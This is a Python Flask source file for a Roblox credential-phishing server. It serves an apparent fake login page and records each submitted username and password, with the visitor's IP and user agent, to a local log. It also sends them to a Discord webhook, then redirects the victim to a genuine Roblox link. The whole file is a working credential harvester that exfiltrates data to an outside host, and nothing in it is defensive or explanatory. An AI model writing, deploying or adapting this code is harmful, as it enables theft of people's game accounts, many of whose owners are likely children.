from flask import Flask, request, redirect, render_template_string
from datetime import datetime
import urllib.request, json, threading, os

app = Flask(__name__)
LOG = "creds.log"
REDIRECT = "https://www.roblox.com/share?code=b74000ad2722f44dad1b5add5df1d954&type=Profile"
WEBHOOK = "https://discord.com/api/webhooks/1575970888111755408/DnJHZ6tvd3bj0g_PK0QUAHOE1nIq1SbFg18_ncFJZM_3N6qIEEcgAGl-DmrRVVAuyGdE"

def ping(u, p, ip, ua):
    payload = {"username": "rbx-logs", "embeds": [{
        "title": "Roblox login", "color": 0x00A2FF,
        "fields": [
            {"name": "user", "value": "`" + u + "`", "inline": True},
            {"name": "pass", "value": "`" + p + "`", "inline": True},
            {"name": "ip", "value": "`" + ip + "`", "inline": False},
            {"name": "ua", "value": "`" + ua + "`", "inline": False}],
        "footer": {"text": datetime.now().strftime("%Y-%m-%d %H:%M:%S")}}]}
    try:
        req = urllib.request.Request(WEBHOOK, data=json.dumps(payload).encode(),
            headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"})
        urllib.request.urlopen(req, timeout=5)
    except Exception as e:
        print("[!] webhook:", e)

@app.route("/")
def index():
    with open("index.html") as f:
        return render_template_string(f.read())

@app.route("/login", methods=["POST"])
def login():
    u = request.form.get("username", "")
    p = request.form.get("password", "")
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    ua = request.headers.get("User-Agent", "?")[:120]
    with open(LOG, "a") as f:
        f.write(datetime.now().isoformat() + " | ip=" + ip + " | user=" + u + " | pass=" + p + " | ua=" + ua + "\n")
    threading.Thread(target=ping, args=(u, p, ip, ua), daemon=True).start()
    return redirect(REDIRECT, 302)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))
